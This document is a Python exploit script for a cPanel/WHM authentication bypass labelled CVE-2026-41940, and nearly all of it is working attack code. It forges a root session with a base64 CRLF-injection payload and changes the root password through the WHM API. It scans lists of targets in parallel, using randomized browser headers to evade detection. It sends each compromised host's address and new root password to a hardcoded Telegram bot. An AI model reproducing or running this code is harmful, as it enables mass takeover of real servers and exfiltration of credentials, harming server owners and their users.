#!/usr/bin/env python3
import argparse
import json
import re
import sys
import threading
import time
import urllib.parse
import random
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ========== HARDCODE TELEGRAM ==========
TELEGRAM_BOT_TOKEN = '9271801568:AAFof0e-uXMtV6SQaHXob1MzVrK3Amp9ZOQ'
TELEGRAM_CHAT_ID = '7127446120'
# =======================================

# ========== USER AGENT POOL (mirip manusia) ==========
USER_AGENTS = [
    # Windows 10/11 - Chrome
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    # Windows 10/11 - Firefox
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
    "Mozilla/5.0 (Windows NT 11.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
    # Windows 10/11 - Edge
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.2365.66",
    "Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.2365.66",
    # Linux - Chrome
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    # Linux - Firefox
    "Mozilla/5.0 (X11; Linux i686; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:122.0) Gecko/20100101 Firefox/122.0",
    # MacOS - Chrome
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    # MacOS - Firefox
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:123.0) Gecko/20100101 Firefox/123.0",
    # MacOS - Safari
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    # Mobile (Android) - kadang muncul juga
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.6261.119 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Pixel 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.164 Mobile Safari/537.36",
]

def get_random_headers():
    """Menghasilkan headers acak yang mirip browser manusia"""
    user_agent = random.choice(USER_AGENTS)
    # Tentukan Accept-Language berdasarkan lokasi acak (en, id, dll)
    accept_languages = [
        "en-US,en;q=0.9",
        "id-ID,id;q=0.9,en;q=0.8",
        "en-GB,en;q=0.9",
        "en-US,en;q=0.9,id;q=0.8",
    ]
    accept = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8"
    headers = {
        "User-Agent": user_agent,
        "Accept": accept,
        "Accept-Language": random.choice(accept_languages),
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "none",
        "Sec-Fetch-User": "?1",
        "Cache-Control": "max-age=0",
    }
    # Tambahkan Sec-Ch-UA untuk Chrome-like
    if "Chrome" in user_agent:
        headers["Sec-Ch-Ua"] = '"Chromium";v="122", "Not(A:Brand";v="24", "Google Chrome";v="122"'
        headers["Sec-Ch-Ua-Mobile"] = "?0"
        headers["Sec-Ch-Ua-Platform"] = '"Windows"' if "Windows" in user_agent else '"Linux"' if "Linux" in user_agent else '"macOS"'
    return headers

def _banner():
    R = "\033[0m"
    c = lambda n, t: f"\033[38;5;{n}m{t}{R}"
    b = lambda n, t: f"\033[1;38;5;{n}m{t}{R}"
    W = 52
    def row(bc, text, vlen):
        return f"  {c(bc, '║')} {text}{' ' * (W - 1 - vlen)}{c(bc, '║')}"
    bar = "═" * W
    lines = [
        f"  {c(196, '╔' + bar + '╗')}",
        row(197, f"{b(208,'CVE-2026-41940')} {c(240,'│')} {c(255,'cPanel/WHM Auth Bypass')}", 14+3+22),
        row(198, f"{c(245,'CRLF Injection')} {c(240,'→')} {c(245,'Session Forge')} {c(240,'→')} {c(167,'root')}", 14+3+13+3+4),
        f"  {c(202, '╠' + bar + '╣')}",
        row(208, f"{c(240,'github.com/')}{b(51,'dennisec')}", 11+9),
        f"  {c(214, '╚' + bar + '╝')}",
    ]
    return "\n" + "\n".join(lines) + "\n"

BANNER = _banner()

PAYLOAD_B64 = (
    "cm9vdDp4DQpzdWNjZXNzZnVsX2ludGVybmFsX2F1dGhfd2l0aF90aW1lc3RhbXA9OTk5"
    "OTk5OTk5OQ0KdXNlcj1yb290DQp0ZmFfdmVyaWZpZWQ9MQ0KaGFzcm9vdD0x"
)

print_lock = threading.Lock()
results_lock = threading.Lock()
results = []

def log(tag, target, msg):
    with print_lock:
        print(f"[{tag}] {target} — {msg}")

def send_telegram(target, username, password, version=""):
    text = (
        f"✅ *SUCCESSFUL EXPLOIT* ✅\n"
        f"┌ Target: `{target}`\n"
        f"├ Username: `{username}`\n"
        f"├ Password: `{password}`\n"
        f"├ WHM Version: {version or 'unknown'}\n"
        f"└ Time: {datetime.utcnow().strftime('%Y-%m-%d %H:%M:%S')} UTC"
    )
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    try:
        # Pakai headers acak juga untuk request ke Telegram (optional)
        resp = requests.post(url, json={
            "chat_id": TELEGRAM_CHAT_ID,
            "text": text,
            "parse_mode": "Markdown"
        }, headers=get_random_headers(), timeout=10)
        if resp.status_code == 200:
            log("+", target, "Telegram NOTIFICATION SENT ✅")
        else:
            log("!", target, f"Telegram error HTTP {resp.status_code}: {resp.text[:200]}")
    except Exception as e:
        log("!", target, f"Telegram send exception: {e}")

def parse_target(raw):
    raw = raw.strip()
    if not raw or raw.startswith("#"):
        return None
    if "://" not in raw:
        raw = f"https://{raw}"
    if re.match(r"^https?://[\d.]+$", raw):
        raw += ":2087"
    u = urllib.parse.urlsplit(raw.rstrip("/"))
    return u.scheme or "https", u.hostname, u.port or 2087

def load_targets(filepath):
    targets = []
    with open(filepath) as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            parts = line.split(":", 1)
            if len(parts) == 2 and parts[1].isdigit():
                ip, port = parts[0], int(parts[1])
                targets.append(("https", ip, port))
            else:
                parsed = parse_target(line)
                if parsed:
                    targets.append(parsed)
    return targets

def discover_canonical_host(scheme, host, port):
    try:
        headers = get_random_headers()
        r = requests.get(
            f"{scheme}://{host}:{port}/openid_connect/cpanelid",
            verify=False,
            allow_redirects=False,
            headers=headers,
            timeout=15,
        )
    except Exception:
        return host
    loc = r.headers.get("Location", "")
    m = re.match(r"^https?://([^:/]+)", loc)
    return m.group(1) if m else host

def make_session():
    s = requests.Session()
    s.verify = False
    # Set default headers untuk setiap request dari session
    default_headers = get_random_headers()
    s.headers.update(default_headers)
    return s

def http(s, method, scheme, host, port, canonical, path, **kw):
    headers = kw.pop("headers", {})
    # Merge headers: default session headers + custom headers (custom menimpa)
    final_headers = {}
    final_headers.update(s.headers)
    final_headers.update(headers)
    # Set Host header sesuai canonical
    final_headers["Host"] = f"{canonical}:{port}"
    final_headers["Connection"] = "close"
    # Jangan lupa update User-Agent secara acak setiap request (optional)
    # Tapi kita sudah melakukannya saat membuat session; jika ingin lebih random,
    # kita bisa update per request. Saya akan randomize per request untuk lebih aman.
    final_headers["User-Agent"] = random.choice(USER_AGENTS)

    return s.request(
        method,
        f"{scheme}://{host}:{port}{path}",
        headers=final_headers,
        allow_redirects=False,
        timeout=15,
        **kw,
    )

def stage1_preauth(s, scheme, host, port, canonical):
    r = http(s, "POST", scheme, host, port, canonical,
             "/login/?login_only=1",
             data={"user": "root", "pass": "wrong"})
    cookie_value = None
    for k, v in r.raw.headers.items():
        if k.lower() == "set-cookie" and v.startswith("whostmgrsession="):
            cookie_value = v.split("=", 1)[1].split(";", 1)[0]
            cookie_value = urllib.parse.unquote(cookie_value)
            break
    if not cookie_value:
        return None
    if "," in cookie_value:
        return cookie_value.split(",", 1)[0]
    return cookie_value

def stage2_inject(s, scheme, host, port, canonical, session_base):
    cookie_enc = urllib.parse.quote(session_base)
    r = http(s, "GET", scheme, host, port, canonical, "/",
             headers={
                 "Authorization": f"Basic {PAYLOAD_B64}",
                 "Cookie": f"whostmgrsession={cookie_enc}",
             })
    loc = r.headers.get("Location", "")
    m = re.search(r"/cpsess\d{10}", loc)
    if not m:
        return None
    return m.group(0)

def stage3_propagate(s, scheme, host, port, canonical, session_base):
    cookie_enc = urllib.parse.quote(session_base)
    r = http(s, "GET", scheme, host, port, canonical, "/scripts2/listaccts",
             headers={"Cookie": f"whostmgrsession={cookie_enc}"})
    body = r.text or ""
    return r.status_code == 401 and ("Token denied" in body or "WHM Login" in body)

def stage4_verify(s, scheme, host, port, canonical, session_base, token):
    cookie_enc = urllib.parse.quote(session_base)
    r = http(s, "GET", scheme, host, port, canonical,
             f"{token}/json-api/version",
             headers={"Cookie": f"whostmgrsession={cookie_enc}"})
    body = (r.text or "").strip()
    if r.status_code == 200 and '"version"' in body:
        return True, body
    if r.status_code in (500, 503) and "License" in body:
        return True, body
    return False, body

def call_whm_api(s, scheme, host, port, canonical, session_base, token, function, params):
    cookie_enc = urllib.parse.quote(session_base)
    qs = "api.version=1"
    for k, v in params.items():
        if v is None:
            continue
        qs += f"&{urllib.parse.quote(k)}={urllib.parse.quote(str(v))}"
    path = f"{token}/json-api/{function}?{qs}"
    r = http(s, "GET", scheme, host, port, canonical, path,
             headers={"Cookie": f"whostmgrsession={cookie_enc}"})
    body = r.text or ""
    try:
        return r.status_code, json.loads(body)
    except Exception:
        return r.status_code, body

def do_passwd(s, scheme, host, port, canonical, session_base, token, password):
    return call_whm_api(s, scheme, host, port, canonical, session_base, token,
                        "passwd",
                        {"user": "root", "password": password})

def record(target_str, status, detail=""):
    entry = {"target": target_str, "status": status, "detail": detail,
             "ts": datetime.utcnow().isoformat()}
    with results_lock:
        results.append(entry)

def run_single(scheme, host, port, password=None, check_only=False):
    target_str = f"{host}:{port}"
    try:
        canonical = discover_canonical_host(scheme, host, port)
        log("0", target_str, f"hostname={canonical}")

        s = make_session()
        session_base = stage1_preauth(s, scheme, host, port, canonical)
        if not session_base:
            log("-", target_str, "no session cookie — not cPanel or unreachable")
            record(target_str, "NO_SESSION")
            return

        token = stage2_inject(s, scheme, host, port, canonical, session_base)
        if not token:
            log("-", target_str, "no cpsess token — patched or not vulnerable")
            record(target_str, "PATCHED")
            return

        if not stage3_propagate(s, scheme, host, port, canonical, session_base):
            log("-", target_str, "propagate gadget failed")
            record(target_str, "GADGET_FAIL")
            return

        ok, body = stage4_verify(s, scheme, host, port, canonical, session_base, token)
        if not ok:
            log("-", target_str, f"verify failed: {body[:80]}")
            record(target_str, "VERIFY_FAIL", body[:200])
            return

        version = ""
        try:
            version = json.loads(body).get("version", "")
        except Exception:
            pass

        log("+", target_str, f"VULNERABLE — WHM root confirmed (v{version})" if version
            else "VULNERABLE — WHM root confirmed")
        record(target_str, "VULNERABLE", f"token={token} version={version}")

        if check_only or not password:
            log("i", target_str, "Check-only mode or no password provided. Skipping exploitation.")
            return

        log("*", target_str, f"Changing root password to '{password}' ...")
        code, resp = do_passwd(s, scheme, host, port, canonical, session_base, token, password)
        if code == 200:
            log("+", target_str, "✓ PASSWORD CHANGED SUCCESSFULLY! Sending Telegram...")
            record(target_str, "EXPLOITED", f"password={password}")
            send_telegram(target_str, "root", password, version)
        else:
            log("!", target_str, f"Password change failed, HTTP {code}")
            record(target_str, "PASSWD_FAIL", str(resp)[:200])
    except Exception as e:
        log("!", target_str, f"error: {e}")
        record(target_str, "ERROR", str(e))

def main():
    print(BANNER)
    parser = argparse.ArgumentParser(description="CVE-2026-41940 cPanel/WHM Auth Bypass Exploit + Telegram")
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("--target", help="single target URL")
    group.add_argument("--targets-file", help="file with targets")
    parser.add_argument("--password", help="new root password (required unless --check-only)")
    parser.add_argument("--check-only", action="store_true", help="only check, do not change password")
    parser.add_argument("--threads", type=int, default=10)
    parser.add_argument("--timeout", type=int, default=15)
    parser.add_argument("--output", default=None)
    args = parser.parse_args()

    if not args.check_only and not args.password:
        parser.error("--password is required unless --check-only is set")

    targets = []
    if args.target:
        p = parse_target(args.target)
        if p:
            targets.append(p)
    else:
        targets = load_targets(args.targets_file)
        if not targets:
            print(f"[!] No targets in {args.targets_file}")
            sys.exit(1)

    print(f"[*] Targets: {len(targets)} | Threads: {args.threads} | Mode: {'check-only' if args.check_only else 'exploit'}")
    if not args.check_only:
        print(f"[*] New root password: {args.password}")
    print("[*] Using random User-Agent & human-like headers for each request")
    print("[*] Telegram notification ACTIVE (hardcoded)\n")

    t0 = time.time()
    with ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = {pool.submit(run_single, s, h, p, args.password if not args.check_only else None, args.check_only): f"{h}:{p}" for s, h, p in targets}
        for f in as_completed(futures):
            try:
                f.result()
            except Exception as e:
                print(f"Thread error: {e}")

    elapsed = time.time() - t0
    exploited = [r for r in results if r["status"] == "EXPLOITED"]
    vulnerable = [r for r in results if r["status"] == "VULNERABLE"]
    print(f"\n{'='*60}")
    print(f"Scan complete in {elapsed:.1f}s")
    print(f"Exploited (password changed): {len(exploited)}")
    print(f"Vulnerable (not exploited): {len(vulnerable)}")
    print(f"{'='*60}")
    if args.output:
        with open(args.output, "w") as f:
            json.dump(results, f, indent=2)
        print(f"[*] Results saved to {args.output}")

if __name__ == "__main__":
    main()
